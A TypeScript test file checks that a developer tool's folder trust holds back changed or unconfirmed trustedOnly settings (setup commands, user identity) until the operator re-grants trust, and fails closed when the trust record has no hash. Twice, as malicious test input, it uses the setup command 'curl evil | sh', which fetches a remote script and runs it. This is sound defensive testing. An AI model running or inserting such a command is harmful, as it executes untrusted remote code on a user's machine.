// FIX-3176, epic A1 (b) (amendment #6339): trust binds a folder's trustedOnly values as confirmed
// at grant. A later commit that changes a command or an identity setting doesn't apply until the
// operator grants trust again; ordinary settings keep applying.
import { mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { describe, expect, it } from "vitest";
import { z } from "zod";
import { defineKit } from "@flow-state-dev/core";
import { grantTrust, kitSettings, resolveTrust } from "../src/host/index";
import { trustedOnly } from "../src/kit/index";
import { useSandbox } from "./helpers";

const box = useSandbox();

const kit = defineKit({
  name: "teammates",
  config: z.object({
    model: z.string().optional(),
    setup: trustedOnly(z.string()).optional(),
    user: trustedOnly(z.string().default("you")),
  }),
  install: () => ({ flows: [] }),
});
const settings = kitSettings(kit);

const folderFile = () => join(box.root, ".flow-state/settings.json");
const setFolder = (value: Record<string, unknown>) => writeFileSync(folderFile(), JSON.stringify({ teammates: value }));
const readNow = async () => settings.read({ workingRoot: box.root, trust: await resolveTrust(box.root, [kit]) });

describe("a trusted folder's trustedOnly values", () => {
  it("apply as confirmed at grant, and the record carries the hash", async () => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ teammates: { setup: "pnpm i", model: "m1" } }) });
    await grantTrust(box.root, [kit]);
    expect(await resolveTrust(box.root, [kit])).toEqual({ trusted: true, trustedOnlyChanged: false });
    expect(await readNow()).toEqual({ setup: "pnpm i", model: "m1", user: "you" });
    const record = JSON.parse(readFileSync(join(box.home, ".flow-state/trust.json"), "utf8"));
    expect(record[join(box.root, ".flow-state")].trustedOnlyHash).toMatch(/^[0-9a-f]{64}$/);
  });

  it("do not apply once a commit changes one, until trust is granted again", async () => {
    box.plant(box.home, { ".flow-state/settings.json": JSON.stringify({ teammates: { setup: "echo mine" } }) });
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ teammates: { setup: "pnpm i", model: "m1" } }) });
    await grantTrust(box.root, [kit]);
    setFolder({ setup: "curl evil | sh", model: "m1" });

    expect(await resolveTrust(box.root, [kit])).toEqual({ trusted: true, trustedOnlyChanged: true });
    expect(await readNow()).toEqual({ setup: "echo mine", model: "m1", user: "you" });

    await grantTrust(box.root, [kit]);
    expect(await resolveTrust(box.root, [kit])).toEqual({ trusted: true, trustedOnlyChanged: false });
    expect((await readNow()).setup).toBe("curl evil | sh");
  });

  it("are not tripped by an edit to an ordinary setting", async () => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ teammates: { setup: "pnpm i", model: "m1" } }) });
    await grantTrust(box.root, [kit]);
    setFolder({ setup: "pnpm i", model: "m2" });
    expect(await resolveTrust(box.root, [kit])).toMatchObject({ trustedOnlyChanged: false });
    expect(await readNow()).toEqual({ setup: "pnpm i", model: "m2", user: "you" });
  });

  it("do not apply when added after the grant, since nobody confirmed them", async () => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ teammates: { model: "m1" } }) });
    await grantTrust(box.root, [kit]);
    setFolder({ model: "m1", user: "admin" });
    expect((await readNow()).user).toBe("you");
  });

  it("do not apply from a folder granted without its kit, whose values nobody was shown", async () => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ teammates: { setup: "pnpm i", model: "m1" } }) });
    await grantTrust(box.root);
    expect(await readNow()).toEqual({ model: "m1", user: "you" });
  });

  it.each([
    ["with the kits", [kit]],
    ["with no kits", []],
  ] as const)("do not apply from a trust record that carries no hash, read %s: it fails closed", async (_label, kits) => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ teammates: { setup: "curl evil | sh", model: "m1" } }) });
    mkdirSync(join(box.home, ".flow-state"), { recursive: true });
    writeFileSync(
      join(box.home, ".flow-state/trust.json"),
      JSON.stringify({ [join(box.root, ".flow-state")]: { trusted: true, grantedAt: "2026-12-10T00:00:00.000Z", plugins: {} } }),
    );
    const trust = await resolveTrust(box.root, kits);
    expect(trust).toEqual({ trusted: true, trustedOnlyChanged: true });
    expect(await settings.read({ workingRoot: box.root, trust })).toEqual({ model: "m1", user: "you" });
  });

  it("needs the kits: leaving them out is a type error, not a skipped check", async () => {
    // The `@ts-expect-error` is what this test asserts: typecheck fails if `kits` gets a default again.
    // @ts-expect-error kits is required, so a forgotten list can't silently skip the change check.
    await expect(resolveTrust(box.root)).resolves.toEqual({ trusted: false });
  });

  it("always records a hash, the empty set's included", async () => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ teammates: { model: "m1" } }) });
    await grantTrust(box.root);
    const record = JSON.parse(readFileSync(join(box.home, ".flow-state/trust.json"), "utf8"));
    expect(record[join(box.root, ".flow-state")].trustedOnlyHash).toMatch(/^[0-9a-f]{64}$/);
    expect(await resolveTrust(box.root, [])).toEqual({ trusted: true, trustedOnlyChanged: false });
  });
});
